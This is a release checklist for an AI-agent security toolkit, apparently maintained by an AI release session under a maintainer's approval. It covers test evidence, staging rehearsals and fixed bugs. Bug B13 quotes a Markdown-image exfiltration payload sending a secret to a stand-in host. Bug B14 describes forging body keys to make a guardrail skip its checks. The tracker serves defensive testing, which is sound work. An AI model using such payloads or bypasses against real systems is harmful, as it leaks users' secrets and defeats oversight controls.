# Release checklist: 0.18.0

The release tracker for the next version. Each criterion has a pass/fail check that someone else can rerun. Keep it current: a later session picks up from the Status and Evidence columns. Earlier trackers are in git history (`git show v0.17.1:RELEASE_CHECKLIST.md`; `git show v0.17.0:RELEASE_CHECKLIST.md`; `git show v0.16.2:RELEASE_CHECKLIST.md` for 0.16.x).

- **Release branch:** `claude/release-0.18.0` (draft PR into `main`; nothing is merged, tagged or published without the maintainer's approval)
- **Baseline:** `main` at `92ad96f` (0.17.1 + PRs #201, #202, #203, #204, #205)
- **Candidate:** the branch head named in the newest "Verification log" entry
- **Verdict (2026-12-10):** RELEASED. 0.18.0 is on PyPI and ghcr.io (approved by the maintainer). R10 and R17 not run and no Codex review (see Residual risks for 0.18.0). R20 (staging acceptance) stays open per deployment, not for the package
- **Scope (0.18.0):** LiteLLM proxy guardrail with the final-body gate, preflight, example config and Docker image (#204); the injection scanner's `exfil_markdown` signal flags nested-alt, angle-bracket and reference-style Markdown images (#205). Also in the diff: a test-only fix (#203), GitHub Actions bumps (#202), a README note (#201). Minor release, new feature; the gateway request path changes only through the injection scanner
- **Target users, supported environments, distribution:** unchanged from 0.15.1: Python 3.11-3.14 on Linux, Windows and macOS; gateway image on Linux; PyPI sdist + wheel and the ghcr.io image from a `v*.*.*` tag on `main` (`release.yml`, `image.yml`). New: the `[litellm]` extra, for LiteLLM 1.113.0 only
- **Owner key:** `claude` = the release session; `maintainer` = the repository owner (decisions, approvals, access); `CI` = GitHub Actions on the PR

Status values: `PASS` (evidence attached), `FAIL`, `OPEN` (not yet run), `BLOCKED` (needs something outside the branch).

## Launch criteria

| # | Criterion | Pass/fail check | Owner | Status | Evidence / blocker |
|---|---|---|---|---|---|
| R1 | Lint, format and types are clean | `ruff check src tests fuzz scripts && ruff format --check src tests fuzz scripts && mypy src` exit 0 | claude, CI | PASS | Clean on `4c63553` (Windows, Python 3.12.10): `ruff check` all passed, `ruff format --check` 168 files formatted, `mypy src` no issues in 59 source files |
| R2 | Full suite passes, coverage >= 90% | `pytest --cov=agentsec --cov-fail-under=90` exit 0 | claude, CI | PASS | Windows, Python 3.12.10, worktree `.venv` (requirements-dev.txt, no LiteLLM installed, so the LiteLLM tests skip here): 2932 passed, 125 skipped, 91.34% (gate 90%), 182 s. The skips are mostly the LiteLLM and optional-SDK tests; those run in R12 and in CI. Linux and Python 3.11/3.13/3.14 run in CI (R4) |
| R3 | Tests are hermetic | New tests use only in-process stubs | claude | PASS | The #204/#205 unit and proxy tests use in-process stubs; `tests/litellm_e2e/` runs LiteLLM in Docker against the local `fake_upstream.py` (deterministic, no real provider; the license comes from an env file outside the repo) |
| R4 | CI matrix green on the PR | Every check on the PR head is `success` | CI | PASS | PR #206 head `c4fd7d3`: 33/33 success; both release workflows reran the full CI on the tag |
| R5 | Clean build | `python -m build --no-isolation` from `requirements-release-tools.txt`; `twine check --strict`; wheel has `py.typed` and `threats.yaml` | claude, CI | PASS | Fresh venv from `requirements-release-tools.txt` with `--require-hashes` (build 1.6.1, twine 7.0.0); `python -m build --no-isolation` on the clean worktree of `4c63553`: sdist + wheel 0.18.0, `twine check --strict` PASSED on both. Wheel sha256 `1b22391490319baeb0df602d9e2888f25f86b09a8db33f083f11ac64b46e7f35`, sdist sha256 `82962d0b8a2f7c7036c1051b951bb79f31b70e7233e44b9727ba1d9601d5cd7b`. Wheel has `agentsec/py.typed`, `agentsec/threatmodel/data/threats.yaml`, `agentsec/integrations/litellm.py`, `litellm_gate.py`, `litellm_policy.py`, `litellm_preflight.py`; METADATA has `Provides-Extra: litellm` and `Requires-Dist: litellm[proxy]<2,>=1.113; extra == "litellm"`. The sdist (172 files) has the same six. Note: the extra's range is `>=1.113,<2`; only 1.113.0 is locked and tested |
| R6 | Clean install through the CLI | Fresh venv, hashed gateway lock + the wheel by hash; `agentsec --version`, `policy validate --strict`, `serve --check` on both example configs | claude | PASS | Fresh venv, `requirements-gateway.txt` with `--require-hashes`, then the wheel by hash (`--require-hashes --no-deps`, sha256 `1b223914...46e7f35`, same file as R5): `pip check` clean, `agentsec 0.18.0`. `policy validate --strict`: `examples/policy.yaml` OK (4 tools), `examples/litellm/policy.yaml` OK (2 tools). `serve --check` OK on `examples/gateway.yaml` (with a generated test `AGENTSEC_DLP_FINGERPRINT_KEY`, which that config requires) and on `examples/gateway.container.yaml` (1 upstream, policy sha256 `2c03251c...`). `examples/claude-code.policy.yaml` under `--strict` exits 1 on 5 argument warnings; it is not one of the checked examples and is unchanged since 0.17.1 |
| R7 | Containment on the reference simulator | `fuzz --target builtin:guarded --categories tool_misuse,exfiltration,prompt_leak --max-asr 0` exit 0, also `--scenarios tool_result`; naive ASR 1.0 | claude, CI | PASS | Installed wheel (R6 venv): guarded 0/200 exit 0 with `--max-asr 0`; 0/100 with `--scenarios tool_result --max-asr 0`; naive 200/200 on the same three categories (ASR 100%), 500/500 over all categories (direct, indirect), 250/250 tool_result. **Simulator, not a model** |
| R8 | Example threat model is current | `threatmodel render` equals `docs/threat-model/EXAMPLE-support-copilot.md` | claude, CI | PASS | `agentsec threatmodel render examples/support-copilot.system.yaml` from the installed wheel equals `docs/threat-model/EXAMPLE-support-copilot.md`: diff empty (49,566 bytes) |
| R9 | Gateway container builds and runs hardened | `docker build`; `serve --check`; read-only, cap-drop ALL, uid 10001; unlisted Host 403, no identity 401; no pip | claude, CI | PASS (CI) | `Dockerfile` unchanged since 0.17.1; CI `container` job rebuilt it with the changed scanner and reran the hardened checks on the PR head |
| R10 | Gateway end to end through `agentsec serve` | Fuzz through the gateway: 0 tool misuse, 0 exfiltration; `audit verify` intact | claude | NOT RUN | No local Ollama on 2026-12-10. Gateway code unchanged; only the injection scanner changed (#205 and the R13 fix), and R7 containment on the simulator passed with it. Residual risk, see below |
| R11 | No known vulnerable dependencies; locks match | pip-audit on every lock in `requirements/`, including `requirements-litellm.txt`; lock.py no diff | claude, CI | PASS | `pip-audit -r <lock> --require-hashes --disable-pip` on 2026-12-10, all 9 locks (runtime, dev, gateway, integrations, litellm, fuzz, build, release-tools, lock-tools): no known vulnerabilities, including `requirements-litellm.txt` (LiteLLM 1.113.0); run by the release session earlier today, not rerun here. `scripts/lock.py` has no check mode (CI reruns it and fails on a diff): `python scripts/lock.py` (uv 0.13.7 from the hashed lock-tools lock) wrote all 9 files and `git diff --exit-code requirements/` was empty, so no diff. GitHub Dependabot, code-scanning and secret-scanning alerts not checked in this run |
| R12 | Optional-SDK integrations | MCP + LangChain tests with `requirements-integrations.txt`; LiteLLM guardrail tests with `requirements-litellm.txt` | claude, CI | PASS | Fresh venv, `requirements-litellm.txt` with `--require-hashes` (LiteLLM 1.113.0) + `--no-deps --no-build-isolation -e .`: `AGENTSEC_REQUIRE_LITELLM_PROXY=1 pytest tests/test_litellm_policy.py tests/test_integration_litellm.py tests/test_integration_litellm_gate.py tests/test_integration_litellm_proxy.py --no-cov`: 670 passed, 53 s. MCP + LangChain/LangGraph: fresh venv, `requirements-integrations.txt` with `--require-hashes` + the candidate wheel by hash: `tests/test_integration_mcp.py tests/test_integration_langchain.py`: 12 passed (agentsec imported from site-packages). The CI `litellm-integration` job result on the PR head is still to be recorded |
| R13 | Security and regression review of the release diff | Independent review of `v0.17.1..HEAD`; confirmed issues fixed with tests that fail before | claude | PASS | Opus reviewer on `v0.17.1..92ad96f`: no critical or high bypass; 3 confirmed: exfil_markdown missed parentheses and `](` in image URLs (medium), CI never ran the gate tests (medium), a client body key could pose as the gate's no-upstream/checked/cache marks (low). All fixed on this branch (`4c63553`, `be92683`) with tests that fail before. Also pinned the `[litellm]` extra to `litellm[proxy]==1.113.0`. Codex review not done: Codex usage limit until 2026-12-13 |
| R14 | Claude SDK 2.x / API `2026-10-21` compatibility | Unchanged since 0.16.0 | claude | PASS (carried) | No change to the Anthropic target or the examples since 0.16.0; `v0.17.1..92ad96f` touches neither |
| R15 | Coverage-guided fuzzing finds no crash | `fuzz/run_fuzzer.py <target>` for every target | CI | PASS | CI fuzz jobs on PR #206 head `c4fd7d3` and on the tag: all targets success |
| R16 | Docs and CHANGELOG match behaviour | Each change has a CHANGELOG line; README current | claude | PASS | CHANGELOG `[0.18.0]` covers #204, #205 and the R13 fixes; README 0.18.0 section; docs/LITELLM.md install section names 0.18.0 and the pinned extra |
| R17 | Live model evaluation | Fuzz matrix against a real model | claude | NOT RUN | No local Ollama on 2026-12-10; the 0.17.1 run (guarded 1/499) is not carried because the scanner changed. Residual risk, see below |
| R18 | Version set | `pyproject.toml` and `agentsec.__version__` = tag; CHANGELOG dated | maintainer | PASS | Both 0.18.0; CHANGELOG `[0.18.0] - 2026-12-10`. The maintainer approved the release on 2026-12-10 ("merge and release when green"). Tag `v0.18.0` goes on the merge commit |
| R19 | Release published from `main` | PR merged, tag on `main`, `release.yml` and `image.yml` succeed | maintainer | PASS | PR #206 merged as `328bb60`; tag `v0.18.0` on it; the maintainer approved both `pypi` deployments; `release.yml` (run 48630062299, 28/28 jobs) and `image.yml` (run 48630062398, 26/26 jobs), both first attempt; PyPI lists 0.18.0 (wheel sha256 `8dbd30a9...48da7a40`, sdist `3bf9a0e5...34d02f16`); GitHub release has 5 assets; `ghcr.io/dustystudy/ai-agent-security-toolkit:0.18.0` is `sha256:a08bbe348c76289cbcec91c9357d9b646cdc7cf1a422f80d866c657b2eeebff1` |
| R20 | Staging acceptance for gateway deployments | `docs/PRODUCTION.md` acceptance in each real deployment | maintainer | BLOCKED | Per deployment. 0.18.0 changes the gateway only through the injection scanner (#205). Rehearsal history below |

## Bugs found this cycle

| # | Bug | Fix | Regression check |
|---|---|---|---|
| B13 | `exfil_markdown` stopped an image URL at the first `)` or `](`, so `![a](https://evil.example/(x)?d=SECRET)` scored nothing (also in 0.17.1) | `injection.py` `_destination_query()`: balanced parentheses, escapes, `](` and angle destinations; nesting capped at 8 (fails toward flagging) | `test_parentheses_in_an_image_url_do_not_hide_its_query` (6 of 7 failed before), no-false-positive and 200k-char timing tests |
| B14 | A client body key (`litellm_no_upstream_llm_call`, `agentsec_final_checked`, `cache_hit`) reached `model_call_details` and could make the gate skip or the tripwire pass; the request hook's param allowlist refused it in enforce mode | `litellm_gate.py`: skip only from LiteLLM's `_handle_logging_proxy_only_error`; marks are a private `str` subclass a JSON body cannot produce | `test_client_body_keys_cannot_pose_as_the_gate_s_marks` (real proxy, gate only), `test_gate_skips_calls_that_send_nothing`, `test_tripwire_withholds_answers_the_gate_never_saw`: all failed before |
| B15 | CI never ran `tests/test_integration_litellm_gate.py` (it skips without LiteLLM) | Added to the `litellm-integration` job | The job runs it with `AGENTSEC_REQUIRE_LITELLM_PROXY=1` |
| B16 | The `[litellm]` extra allowed `litellm[proxy]>=1.113,<2`, which the guardrail refuses to start on | Pinned to `==1.113.0` | Wheel METADATA |

## Staging rehearsal (R20a)

Run 2026-11-28 by the release session in its cloud container, Docker 29.9.3, against **0.15.0 from PyPI** (wheel sha256 `4767f2d5...4d490f`, matches PyPI) and, for rollback, 0.14.1 from PyPI (`805df0b5...42e3`). The container registry's blob host is blocked from this container, so the published image `sha256:bcfcbec2...` could not be pulled; the gateway images were built from the tag's `Dockerfile` and `requirements-gateway.txt` (hash-pinned, same digest-pinned base), installing the PyPI wheel instead of building from source. The gateway ran as in production: `--read-only --cap-drop ALL --security-opt no-new-privileges`, uid 10001, signed bundle with `state_file`, `tokens`, `audit.siem` over HTTPS, admin listener on loopback.

**Topology (stand-ins, no real services).** Two internal Docker networks. *Employee* network: an identity proxy at a fixed `/32` (`trusted_proxies` and `listen.allowed_clients`) that maps an SSO cookie to `X-Auth-Request-User`/`-Groups` from an IdP user file and drops client-sent identity headers; employee clients. *Backend* network: two model stubs, an MCP server (`tickets`: `read_ticket`, `close_ticket`), a SIEM HTTPS collector, all with certificates from a throwaway internal CA, and a model stub with a certificate from an untrusted CA. Only the gateway is on both. Bundle groups: `ml-platform` (models `llama-a`, `llama-rogue`; tools `read_ticket`, `close_ticket`, `send_email`) and `support` (model `llama-b`; `read_ticket` only), taint deny.

| Control | Check | Result |
|---|---|---|
| Identity | alice (ml-platform) sees only `llama-a`, `llama-rogue`; bob (support) only `llama-b`; each gets 404 on the other's model; both chat on their own | PASS |
| Identity | MCP `tools/list`: alice gets `read_ticket` + `close_ticket`, bob only `read_ticket` | PASS |
| Identity | A user in no bundle group gets 403; no SSO session gets 401 | PASS |
| Offboarding | erin mints an access token through SSO (201); it works; a token cannot mint tokens (403) | PASS |
| Offboarding | erin removed from the IdP: SSO refused (401); her token still works until offboarding runs (the documented gap) | PASS |
| Offboarding | `token offboard` with `{"disabled_users": ["Erin@STG.example"]}` (different case, the 0.15.0 fix): exit 0, 1 revoked; her token now gets 401; alice unaffected; the trusted header for erin from the proxy gets 403 `user_disabled` | PASS |
| Network | Forged identity headers sent straight to the gateway from an employee address: 403 `client_not_allowed`. Forged user or group headers through the proxy are dropped or replaced by the IdP's | PASS |
| Network | From the employee network, model and MCP upstreams are unreachable by IP (network unreachable) and by name (no resolution) | PASS |
| Network | `probe-isolation --gateway-host` from the employee network: 0 reachable, 4 isolated, exit 0. Control run on the backend network: 4 reachable, exit 1 | PASS (needed F1 workaround on 0.15.0) |
| TLS | Model and MCP upstreams with the internal CA validate inside the gateway container (`SSL_CERT_FILE`); the untrusted-CA upstream gets 502 `upstream_error` | PASS |
| Tool authorization | MCP: alice's `read_ticket` returns the ticket; `close_ticket` after it is denied by taint; bob's `close_ticket` is denied (not in policy). The MCP server log shows `read_ticket` only: no downstream close | PASS |
| Tool authorization | Model path: bob's model asks for `read_ticket`, delivered; alice's model asks for `send_email` after a `role: tool` message, withheld ("A tool call was withheld by policy.") | PASS |
| Audit | Both model-path requests traced by `x-request-id` in the audit file (5 and 9 records: `tool_decision`, `gateway_tool_calls_withheld`) and the SIEM copy (same counts) | PASS |
| Audit | SIEM got every record (133/133 at the checkpoint, 273/273 at the end) with matching `hash`; bearer auth accepted; backlog, dropped and write-failure metrics 0 | PASS |
| Audit | Chain verified against a checkpoint held off the gateway host (`audit verify --checkpoint`); a copy with the last record removed fails with "truncated" | PASS |
| Audit | Synthetic AWS key in a prompt: 400 `outbound_blocked`, never reached the model; synthetic GitHub token in model output: redacted. Neither value, nor the SIEM token, is in the audit file, the SIEM copy or the model's request log | PASS |
| Rollback | 0.15.0 stopped, 0.14.1 started on the same volume: chat works, erin's revoked token still 401, MCP read allowed and close denied | PASS |
| Rollback | Bundle reissued at revision 2 (same policies): 0.14.1 accepts it and records revision 2; the revision-1 bundle is then refused at start ("rollback refused", exit 2) | PASS |
| Roll forward | 0.15.0 with revision 2: the full employee-side run passes again (29/29); erin re-added to the IdP is still refused (`user_disabled`); the chain verifies across all five restarts and both versions (273 records) against the earlier checkpoint | PASS |

Mocks: every upstream, the identity proxy, the IdP and the SIEM are stand-ins; no real IdP, model, MCP server, log pipeline or registry was used. No cloud resources were created.

**Findings**

| # | Finding | Severity | Resolution |
|---|---|---|---|
| F1 | `probe-isolation` refused to start ("environment variable ... is not set") when `dlp.fingerprint_key` was not readable, in a bundle group or at top level. The docs say it needs no secrets and should run from a client workstation, so the rollout gate needed the gateway's DLP key copied to workstations. | Medium (pushes a secret onto client machines; a workaround exists) | Fixed on this branch: the probe never reads the key; a malformed reference still fails; `serve --check` still needs it. 5 new tests in `tests/test_gateway_probe.py`, 4 fail on 0.15.0. Workaround for 0.15.0: any placeholder of 32+ characters. Rechecked in the rehearsal with the branch's `src`: exit 0 with no key |
| F2 | No documented way to trust an internal CA for HTTPS upstreams. | Low (docs) | `SSL_CERT_FILE` works for both the model and MCP clients; documented in GATEWAY.md, "Container image" |
| F3 | The published image could not be pulled here, so its digest and attestation were not checked in this run. | Open, environment | The deployment's R20 run must pull `ghcr.io/dustystudy/ai-agent-security-toolkit:0.15.0` and run `gh attestation verify` as in GATEWAY.md, "Container image" |

## Staging rehearsal on AWS (R20b)

Run 2026-11-28 22:28-22:38 UTC in the maintainer's AWS dev account (…3329), us-east-1, from a Remote Control session on the maintainer's computer. The maintainer ran `create.ps1` themselves and named the `ssm send-command` steps, as their Claude Code settings and AWS guard hook require. Kit: `scripts/staging-rehearsal` at `15079d7`, `MODE=aws`.

**Images.** `gh attestation verify` with `--signer-workflow .../image.yml` passed for `0.15.0` (`--source-ref refs/tags/v0.15.0`; `sha256:bcfcbec23e4ebe6a75d99fa92cfc7b6c769542e3db779d591bd383e215982d21`, source `5dabd667`) and `0.14.1` (`refs/tags/v0.14.1`; `sha256:10eb889ef5dc17cda62f33ae0e1b3532ef1b3862ece22628df062dfb917873eb`, source `a4f95bf4`). Both hosts pulled them by digest, and RepoDigests matched. Fluent Bit was `aws-for-fluent-bit:stable` (`sha256:fd97e218...`).

**Topology.** One VPC with two subnets. The employee host is in one (security group: no inbound). The gateway host is in the other (security group: inbound TCP 8080 from the employee group only). The gateway host runs the identity proxy (published on 8080), the gateway (container network only, not published) and the stand-ins on 9441-9445. Fluent Bit ships `audit.jsonl` to CloudWatch Logs. The audit checkpoint is stored in S3, off the gateway host.

| Control | Result |
|---|---|
| Identity, tokens, offboarding | 32 of 32 employee checks passed on the first run (identity 10, network 12, tools 5, secrets 2, mint 3), plus I3 and I4: erin's SSO session was refused after IdP removal, her token worked until `token offboard` (revoked 1, exit 0), then got 401; alice was unaffected |
| Network | Employee host: forged headers straight to the gateway timed out; through the proxy they were dropped or replaced; all six stand-in and admin ports timed out (security group). `probe-isolation` from the employee host: 0 reachable, 4 isolated, exit 0. Control on the gateway host: 4 reachable, exit 1 |
| TLS | Internal-CA model and MCP upstreams validated; the untrusted-CA upstream got 502 |
| Tool authorization | MCP read returned; close after it was denied by taint; bob's close was denied (default deny). Model path: read call delivered; `send_email` after tool output was withheld |
| Audit | Both request ids found in the audit file, the SIEM copy and CloudWatch with matching counts (5 and 9), in the first run and the final run. At the end, 239 audit records, 239 CloudWatch events, and every hash present. `audit verify --checkpoint` (checkpoint seq 99 from S3) passed at 100 and at 239 records; a truncated copy failed. The synthetic AWS key, GitHub token and SIEM token appear 0 times in the audit file, the SIEM copy and the log group. Backlog, dropped and write-failure metrics were 0 |
| Rollback | 0.14.1 with bundle rev 1: smoke 3/3, tools 5/5. 0.14.1 with rev 2: started, state shows revision 2, smoke 3/3. 0.14.1 with rev 1 again: exit 2, "rollback refused". Forward to 0.15.0 with rev 2: identity, network, tools, secrets and smoke all passed; re-added erin still got 403 `user_disabled` |

Corrections during the run: the first gateway-side control used `127.0.0.1` from inside a container, so it reached nothing and could not fail. Rerun against the gateway's private IP, it showed model-a and siem reachable, as a control should. The kit README now says to use the private IP.

Mocks: identity proxy, IdP user file, model, MCP and SIEM stand-ins. The network, security groups, CloudWatch, S3 and the published images were real.

**AWS resources** (all tagged `Project=agentsec-staging-check`; the instances self-terminate about 115 minutes after boot): instances `i-0a8cce9c7a72274be` and `i-0ec64f534b8faf4ad`, `sg-0b81d7bb6371566ab`, `sg-0f991b152148ca6a2`, `subnet-0d11fb4611feec350`, `subnet-043a04097a221e2e4`, `rtb-04c7d053175af4d39`, `igw-06ba546eeba150dcb`, `vpc-01280a34709470dd7`, IAM role, instance profile and inline policy `agentsec-staging-ec2`, bucket `agentsec-staging-ckpt-...3329-lnexyv`, log group `/agentsec-staging/audit`. Teardown: **done**, 22:41 UTC. The maintainer ran `teardown.ps1` (the AWS guard hook blocks deletes from Claude): 0 failed steps. A read-only check at 22:42 UTC found both root volumes `InvalidVolume.NotFound`, both instances terminated, and no tagged VPC or volume, IAM role or instance profile, bucket (404) or log group. Only stale tagging-API records remain, and those expire by themselves. The resources existed for about 13 minutes.

## Verification log

- **2026-12-10, 0.18.0 published from `328bb60` (tag `v0.18.0`).** Both release workflows reran the full CI on the tag and succeeded on the first attempt. Checked afterwards against the PyPI JSON API (0.18.0 is the latest version), the GitHub release (5 assets) and the ghcr.io image index for `:0.18.0`.

### 2026-12-10: release-review fixes and licensed e2e

- Head `e1e830b` (merge of `claude/r13-fixes` `be92683`) and `dc3e93e` (test-only: the bracket-heavy timing bound 2.0 s -> 5.0 s after a 2.05 s CI run; 0.58 s locally).
- Licensed Docker e2e (`tests/litellm_e2e`, Enterprise license active) on `e1e830b`: 67/67 on `ghcr.io/berriai/litellm:v1.113.0@sha256:fa0193a7...` and 67/67 on `v1.113.0-rc.1@sha256:5e87f490...`.
- Both images set LiteLLM's no-upstream marker only in `litellm/proxy/utils.py:4932` (`_handle_logging_proxy_only_error`), which is the one caller the gate now trusts.
- R13 fix branch checks: ruff, format, mypy clean; full suite 2943 passed, 91.29%; LiteLLM tests 671 passed with `AGENTSEC_REQUIRE_LITELLM_PROXY=1`.


Newest first. Say what ran, where, and whether it used mocks.

- **2026-12-10, 0.18.0 candidate on `claude/release-0.18.0` (head `4c63553`: `main` at `92ad96f` + "Prepare 0.18.0" `299aee7` + the CI test-step commit), local Windows 11, Python 3.12.10.** R1 clean; R2 2932 passed, 125 skipped, 91.34% (LiteLLM tests skip without the extra); R5 sdist + wheel 0.18.0 from a clean worktree, `twine check --strict` passed, wheel has `py.typed`, `threats.yaml` and the four `integrations/litellm*.py` modules; R6 wheel installed by hash into a fresh venv from the hashed gateway lock, `agentsec 0.18.0`, `policy validate --strict` and `serve --check` OK; R7 guarded 0/200 and 0/100 (tool_result), naive 200/200; R8 diff empty; R11 pip-audit clean on all 9 locks, `scripts/lock.py` no diff; R12 LiteLLM 670 passed, MCP + LangChain 12 passed. Not run in this entry: R3, R4, R9, R10, R13, R15, R16, R17 (Ollama was not running on this machine, so R10 and R17 could not start). Mocks: built-in simulators (R7); the LiteLLM tests run the real, exact LiteLLM proxy with no upstream called. No live LLM or paid provider was called. No cloud resources were created.

- **2026-12-05, 0.17.1 published from `fbea468` (tag `v0.17.1`).** Both release workflows reran the full CI on the tag and succeeded on the first attempt. Checked afterwards against the PyPI simple index (the JSON API lagged a few minutes), the GitHub release (5 assets) and the ghcr.io registry index digest.

- **2026-12-05, 0.17.1 candidate on `claude/release-0.17.1` (`main` at `cdae62a` + version and doc notes, `5a3bc50`), local Windows 11, Python 3.12, Docker Desktop, Ollama.** R1 clean; R2 Windows, Python 3.12, candidate source on `PYTHONPATH`: 2386 passed, 38 skipped, 94.92%. R5-R8 and R12 on a clean worktree of `5a3bc50` and its wheel by hash; R10 and R17 live against `llama3.1:8b` on `a1e8ec0` (same code; the later commits are docs, version and the relay script); R13 independent review, nothing blocking. R4 and R15 run in CI on the PR. Mocks: built-in simulators (R7). Real model: local Ollama, no paid provider. No cloud resources were created.

- **2026-12-05, 0.17.0 published from `de610e3` (tag `v0.17.0`).** Both release workflows reran the full CI on the tag and succeeded on the first attempt. Checked afterwards against the public PyPI JSON API, the GitHub release (5 assets) and the ghcr.io registry index digest.

- **2026-12-05, 0.17.0 candidate on `claude/release-0.17.0` (`main` at `bed0e2c` + 2 commits: version/B7 `aaf891f`, review fixes `327c1cc`), local Windows 11, Python 3.12, Docker.** R1 clean; R2 2380 passed, 38 skipped, 94.93% on `327c1cc`; R5-R7 and R9 on a clean worktree of `aaf891f` and its wheel by hash (the later commit changes `dashboard.py`, `render.py` and tests only); R8 on both; R10 and R10a on a wheel of `bed0e2c` (the code under review; B8-B10 fixes are covered by tests, not re-run live); R12 12 passed; R13 independent review plus the live check, three findings fixed (B8-B10). R4 and R15 run in CI on the PR. Mocks: built-in simulators (R7), a stub upstream running `NaiveAgent` (R10). No live model or paid provider was called. No cloud resources were created.

- **2026-12-05, 0.16.2 published from `2bdd75f` (tag `v0.16.2`).** Both release workflows reran the full CI on the tag; the image job needed one re-run (B7). Checked afterwards against the public PyPI JSON API, the GitHub release (5 assets) and the ghcr.io registry index digest.

- **2026-12-05, 0.16.2 candidate on `claude/release-0.16.2` (`main` at `9c181a8` + the B6 fix and version bump).** 0.16.1 published to PyPI from `9c181a8` (checked against the PyPI JSON API and the GitHub release); its image build was blocked from the Alpine CDN (B6). The only changes are the `image.yml` allowlist entry, version strings and docs. The image build, Trivy scan and push run in `image.yml` on the tag. Mocks: none. No cloud resources were created.

- **2026-12-05, 0.16.1 candidate on `claude/release-0.16.1` (`main` at `c2d4716` + the B5 fix and version bump), local Windows 11, Docker.** 0.16.0 published to PyPI from `c2d4716` (checked against the PyPI JSON API and the GitHub release); its image run failed the Trivy gate (B5). The patched image built locally: the four flagged packages are at their fixed versions, no pip, uid 10001, `serve --check` OK on `gateway.container.yaml` read-only with cap-drop ALL. No Python code changed since the 0.16.0 verification. The Trivy scan itself runs in `image.yml` on the tag. Mocks: none. No cloud resources were created.

- **2026-12-05, 0.16.0 candidate on `claude/release-next` (baseline `7251b30` + 3 commits), local Windows 11, Python 3.12.10, Docker 29.9.3.** R1 clean; R2 2361 passed, 38 skipped, 94.88% (baseline on the same machine: 16 failed, B2-B3); R5-R8 from a clean worktree and the wheel installed by hash into a fresh venv; R9 image built and run hardened; R12 12 passed; R11 from GitHub alerts (pip-audit blocked locally). Commits covered: the code commit `6d9c8b0` and changelog commit `1b052dd`; the version bump commit after them changes only version strings, CHANGELOG, README and this file. R4 and R15 run in CI on the draft PR. Mocks: built-in simulators (R7), the fake Anthropic client in tests. No live model or paid provider was called. No cloud resources were created.

- **2026-11-28, 0.15.1 published from `36c1f47` (tag `v0.15.1`).** Both release workflows reran the full CI on the tag and succeeded. Checked afterwards against the public PyPI JSON API, the GitHub release (5 assets) and the ghcr.io registry manifest digest.

- **2026-11-28, 0.15.1 candidate (`main` at `18ecc1e` + the version bump on this branch), local Linux, Python 3.13.18.** R1 clean; R2 2388 passed, 6 skipped, 95.53%; R5 sdist + wheel 0.15.1 from a clean worktree, `twine check --strict` passed; R6 wheel install: `agentsec --version` 0.15.1, `policy validate --strict` OK, `serve --check` OK on both example configs, `probe-isolation` with `AGENTSEC_DLP_FINGERPRINT_KEY` unset: exit 0 (the F1 fix). R20a and R20b (staging rehearsals) ran on 0.15.0 the same day; 0.15.1 changes no request-path code. CI reruns on the PR and on the tag. Mocks: none beyond the test suite's stubs.

- **2026-11-28, branch `claude/project-thread-jp5e68` (`main` at `8863157` + the F1 fix), local Linux, Python 3.13.18.** R1 clean; R2 2388 passed, 6 skipped, 95.53%. R20a staging rehearsal as above (0.15.0 and 0.14.1 from PyPI). Mocks: stand-ins listed above. No cloud resources were created.

- **2026-11-28, 0.15.0 published from `5dabd66` (tag `v0.15.0`).** Both release workflows reran the full CI on the tag and succeeded; checked afterwards from the public PyPI JSON API, the GitHub release (5 assets) and the ghcr.io registry manifest digest.

- **2026-11-28, 0.15.0 candidate (`307b85b` on `main` + version bump), local Linux, Python 3.13.18.** R1 clean on `307b85b`; R2 2383 passed, 6 skipped, 95.53%; R5 sdist + wheel 0.15.0 from a clean worktree, `twine check --strict` passed; R6 `agentsec --version` 0.15.0, `policy validate --strict` OK, `serve --check` OK on both example gateway configs (no example uses a plain `localhost` SIEM target); R7 guarded 0/200 and tool_result with `--max-asr 0`; R11 pip-audit clean on four locks. Not rerun locally, evidence from 0.14.1 stands: R9 container (CI `container` job green on PR #178), R10 stub-model gateway run (the 0.15.0 code changes are in offboarding, the CLI, SIEM URL checks and SAML sign-in, none on the chat or MCP request path), R12 (CI `integrations` green), R15 (CI fuzz green). Mocks: built-in simulator only. No cloud resources were created.

- **2026-11-28, 0.14.1 release commit (version bump on top of `320af0b`; PR #176 head), local Linux, Python 3.13.18.** R1 clean; R2 2368 passed, 6 skipped, 95.50%; R5 sdist + wheel 0.14.1 built, `twine check --strict` passed; R6 `agentsec --version` 0.14.1, `policy validate --strict` OK; R7 guarded 0/200 with `--max-asr 0`; R11 lock.py no diff. The bump changes only version strings, CHANGELOG, README and this file, so the R9, R10, R12 and R15 evidence from `379e8e1` stands. CI reruns on the PR head and again on the tag. Mocks: built-in simulator only.
- **2026-11-28, candidate `379e8e1` + README/tracker (final head: see PR #176), local Linux, Python 3.13.18, Docker 29.9.3.** R1 clean; R2 2368 passed, 6 skipped, 95.50%; R4 CI 32/32 on `379e8e1`; R5-R8 from a clean worktree and a non-editable wheel; R9 image built and run hardened; R10 real `agentsec serve` with a stub upstream, three stream modes; R11 pip-audit clean; R12 12 passed; R15 11 targets, 0 crashes. The commit after `379e8e1` changes only README.md and this file; R1, R2 and CI were rerun on it. Mocks: built-in simulators (R7), a local stub upstream (R10), in-process stubs in tests. No live model or paid provider was called. No cloud resources were created.
- **2026-11-28, baseline `ee72330` (`main`), local Linux, Python 3.13.18.** R1 clean; R2 2285 passed, 6 skipped, 95.44% coverage; R5 built and `twine check --strict` passed; R6 wheel install OK; R7 guarded 0/200 and 0/100, naive 500/500; R8 diff empty; R11 pip-audit clean on four locks, lock.py no diff. Mocks: built-in simulators only.

## How a release is published

Pushing a `vX.Y.Z` tag on a commit of `main` starts two workflows. Both first rerun the full CI suite
(`ci.yml` as a reusable workflow) on the tagged commit, and refuse a tag that is not on `main` or does
not match `pyproject.toml`.

- `release.yml`: build, SBOM, provenance attestation, GitHub Release, then PyPI through trusted
  publishing (OIDC; no PyPI token is stored anywhere).
- `image.yml`: build, smoke test, Trivy scan, push to ghcr.io with the workflow's own `GITHUB_TOKEN`,
  provenance attestation by image digest, verify. The base image is pinned by digest in `Dockerfile`.

The PyPI upload and the ghcr.io push run in the protected `pypi` environment (the one the PyPI trusted
publisher points at), so each waits for the maintainer's approval in the Actions run: two approvals
per release, one per workflow. Its protection rules (Settings, Environments, `pypi`) must keep the
maintainer as required reviewer, with prevent self-review off for a sole maintainer, and should limit
deployments to `v*.*.*` tags.

## Residual risks for 0.18.0 (2026-12-10)

- R10 and R17 not run: no local model. The injection scanner changed (#205, B13); simulator containment (R7) passed with it, but no real-model run backs the change.
- No Codex review of this release (usage limit until 2026-12-13); the R13 review was by an Opus reviewer.
